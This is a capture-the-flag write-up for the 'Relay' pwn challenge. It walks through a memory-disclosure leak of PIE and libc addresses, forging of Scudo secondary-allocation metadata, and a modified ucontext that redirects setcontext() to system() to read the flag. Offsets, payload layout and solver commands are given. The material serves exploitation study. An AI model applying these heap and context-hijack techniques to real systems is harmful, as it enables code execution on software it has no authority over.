# Relay — Pwn Writeup

| Field | Value |
|---|---|
| Category | Pwn |
| Service | `136.71.32.116:6026` |
| Architecture | Linux x86-64 |
| Runtime | PIE executable, supplied glibc and Scudo runtime |
| Result | Flag retrieved |

## 1. Challenge overview

Relay is an interactive waypoint/relay console. Its description says: “No leaks, no handouts, and nothing is for free. This decoder keeps its mouth shut. It decodes your signal and tells you nothing.”

The exploit chain developed for the supplied build was:

1. Create a channel object containing a recognizable `LINK!!` marker.
2. Allocate many small objects and use the audit operation to inspect memory immediately before each allocation.
3. Recover a channel callback pointer and a resolved libc `write` pointer.
4. Calculate the PIE and libc bases.
5. Reserve a large Scudo secondary allocation and modify its metadata through `calibrate`.
6. Release the allocation, bookmark a valid context, then upload a modified context into the fixed workspace.
7. Trigger `wake`, which calls `setcontext()` and transfers execution to `system()`.
8. Read the flag file.

## 2. Reconnaissance and interface

The provided files included the challenge executable, a launcher, and the challenge-specific runtime libraries. The launcher sets Scudo options and loads the supplied runtime.

Initial inspection used:

```bash
file challenge
nm -n challenge
strings -a challenge
```

The console prompt is:

```text
[ORION-7] waypoint>
```

The important commands for the exploit were:

| Command | Role |
|---|---|
| `assign` | Create the relay channel |
| `register` | Allocate small registered objects |
| `audit` | Read a memory range relative to an object |
| `reserve` | Request a large allocation |
| `calibrate` | Modify selected allocation-adjacent fields |
| `release` | Free the reserved allocation |
| `bookmark` | Save a CPU context |
| `upload` | Load attacker-controlled bytes |
| `align` | Place the uploaded data at the expected workspace address |
| `wake` | Restore the saved CPU context |

## 3. The audit information disclosure

The `audit` path uses `process_vm_readv()` to read memory from the current process. The offset validation permits negative offsets, so an audit can inspect memory preceding a registered allocation.

The relevant command format is:

```text
audit <id> <offset> <length>
```

Early attempts with larger windows returned only zero bytes. The reason is that the target clears its output buffer when the complete `process_vm_readv()` request cannot be fulfilled. A smaller, adjacent-window scan worked reliably:

```text
audit <id> -128 128
```

The output was captured and searched as binary data rather than relying on terminal rendering. This matters because raw pointer bytes often appear as replacement characters or other non-printable output.

## 4. Finding the `LINK!!` channel object

The solver first creates a channel:

```text
assign relay
```

The channel is allocated before the scan objects. It contains the marker:

```text
LINK!!
```

The exploit then registers 254 objects:

```text
register 128
```

repeated 254 times. The channel receives ID 0, and the scan objects receive IDs 1 through 254.

Each scan object is used to read the preceding `0x80` bytes:

```text
audit 1 -128 128
audit 2 -128 128
...
audit 254 -128 128
```

The solver searches the combined output for `LINK!!`. In the supplied build, three 64-bit fields follow the marker:

| Relative to marker | Field |
|---:|---|
| `+0x08` | Channel self-pointer |
| `+0x10` | Callback pointer |
| `+0x18` | Resolved `write` pointer |

The solver parses them as little-endian qwords:

```python
self_ptr, callback, write_ptr = struct.unpack_from(
    "<QQQ", blob, marker_position + 8
)
```

The self-pointer provides a consistency check. The callback and `write` pointers are the useful leaks.

## 5. Calculating PIE and libc bases

For the supplied executable, the callback points to a function at static offset `0x28e0`:

```python
pie_base = callback - 0x28e0
```

The leaked `write` address belongs to the supplied libc, where `write` has offset `0x11c7f0`:

```python
libc_base = write_ptr - 0x11c7f0
```

The solver checks that both calculated bases are page-aligned:

```python
(pie_base & 0xfff) == 0
(libc_base & 0xfff) == 0
```

One successful run produced:

```text
[+] PIE base:  0x712b10f40000
[+] libc base: 0x712b10d0b000
```

These are example addresses from one connection. ASLR means they change between processes; the solver must leak and calculate fresh addresses in the same connection that it exploits.

## 6. Scudo secondary allocation

The exploit next requests a large allocation:

```text
reserve 131072
```

The requested size is:

```text
131072 = 0x20000
```

With the channel and 254 registered objects already created, the reserved object receives ID 255 in the supplied build.

This size is handled by Scudo’s secondary allocator. The secondary-allocation metadata is stored immediately before the user pointer. The two qwords used by the exploit are:

| Relative to user pointer | Field |
|---:|---|
| `-0x30` | Mapping base |
| `-0x28` | Mapping size |

For this allocation, the normal mapping size is `0x21000`, and the user pointer is positioned `0x1000` bytes after the mapping base.

## 7. Modifying the secondary-allocation metadata

The `calibrate` operation accepts a write spanning the two metadata qwords at offset `-48` (`-0x30`) with length 16.

The target workspace is the global `relay_workspace`, at executable offset `0xb000`:

```python
fake_map_base = pie_base + 0xb000
fake_map_size = 0x21000
calibrate_data = struct.pack("<QQ", fake_map_base, fake_map_size)
```

The exploit sends:

```text
calibrate 255 -48 16
```

followed immediately by the 16 raw bytes. It then frees the allocation:

```text
release 255
```

This is the allocator-manipulation step that makes the later fixed-address workspace placement possible in the supplied challenge build.

## 8. Bookmarking a valid context

The challenge provides `bookmark` and `wake` operations backed by glibc context functions.

The bookmark path saves a CPU context with `getcontext()` in the global workspace. It also stores a pointer to that context in the workspace header.

For the supplied build:

```python
workspace = pie_base + 0xb000
target = pie_base + 0xc000
context = target + 0x10
```

The workspace view used by the exploit is one page into `relay_workspace`. The first qword at the target is used as the pointer to the context structure.

The important strategy is to start from a context that the program itself initialized. That keeps non-register state, such as floating-point state bookkeeping and the signal mask, in a valid form. The uploaded payload changes only the portion needed for the command pointer and selected registers.

## 9. Building the modified ucontext

On x86-64 glibc, the general-register area within `ucontext_t` contains the registers at known offsets. The exploit uses these offsets in the supplied libc build:

| Offset from `ucontext` | Register |
|---:|---|
| `0x68` | RDI |
| `0x70` | RSI |
| `0x88` | RDX |
| `0xa0` | RSP |
| `0xa8` | RIP |

The command string is placed at the beginning of the context area:

```python
command = b"cat /app/flag.txt /flag.txt 2>/dev/null\0"
```

The relevant context fields are set to:

```python
RDI = context
RSP = target + 0xf08
RIP = libc_base + 0x58750
```

In the supplied libc, `libc_base + 0x58750` is the address of `system()`.

The command pointer is passed in RDI, so when `setcontext()` restores the registers and resumes at `system()`, the command string becomes the first argument.

The payload is 192 bytes (`0xc0`) long. It begins with a pointer to the context at `target + 0x10`, then places the command string and overwrites the required register slots. The rest of the previously saved context is left intact.

## 10. Uploading the context to the workspace

The payload is uploaded with:

```text
upload 192
```

The solver sends the raw 192-byte payload immediately after the command line.

It then requests the fixed-size placement:

```text
align 131072
```

The challenge’s alignment/preparation path places the uploaded content at the expected workspace address after the forged allocation metadata has been processed.

The solver checks for an `aligned` response before continuing.

## 11. Triggering `setcontext()` and reading the flag

The final command is:

```text
wake
```

The wake path obtains the context pointer from the workspace and calls `setcontext()` with it. The restored register state resumes execution at `system()` with the command string in RDI.

The command attempts to read:

```text
/app/flag.txt
/flag.txt
```

The actual flag was successfully retrieved during the solve.

## 12. Automation

`relay_solve.py` uses Python’s standard library. It performs all stages in one TCP connection:

1. Connect and create the channel.
2. Register 254 scan objects.
3. Audit each object’s preceding `0x80` bytes.
4. Find `LINK!!` and extract the three qwords.
5. Calculate PIE and libc bases.
6. Reserve allocation ID 255.
7. Forge the Scudo secondary-allocation metadata.
8. Release the reservation and bookmark a valid context.
9. Upload the modified context.
10. Align the workspace and trigger `wake`.
11. Collect the remote output.

Run it against an active authorized instance with:

```bash
python3 relay_solve.py 136.71.32.116 6026
```

The solver retries up to three times because the heap layout can vary between fresh connections. It depends on the exact supplied challenge executable and glibc offsets.

## 13. Debugging observations

### Large audit requests can be misleading

A request that crosses an unmapped region may be cleared by the target. The useful scan used one `0x80`-byte region before each object rather than a single large read.

### A leak script is not the full exploit

The `relay_leak_v2.py` helper only demonstrates the information-disclosure stage. The final solver must repeat the leak and continue with the same TCP connection; addresses from a previous process cannot safely be reused.

### The context must be based on a valid saved context

The exploit first invokes `bookmark`, then selectively modifies the saved context. This avoids having to invent every field in a complete glibc `ucontext_t` structure.

## 14. Takeaways

- Self-process memory-reading interfaces can become disclosure primitives when offset validation is too permissive.
- Scanning multiple small adjacent memory windows can be more reliable than one large request.
- Function pointers in a heap object can disclose both executable and libc addresses.
- Scudo’s secondary-allocation metadata is security-critical allocator state.
- `getcontext()` / `setcontext()` become dangerous when a program restores a context that can be modified by untrusted input.
- A context-restoration API can become a control-flow transfer primitive when the saved RIP and argument registers are attacker-controlled.

Relay combined a memory disclosure, independent PIE/libc leaks, Scudo metadata manipulation, fixed-address workspace placement, and a modified `setcontext()` frame to obtain code execution.
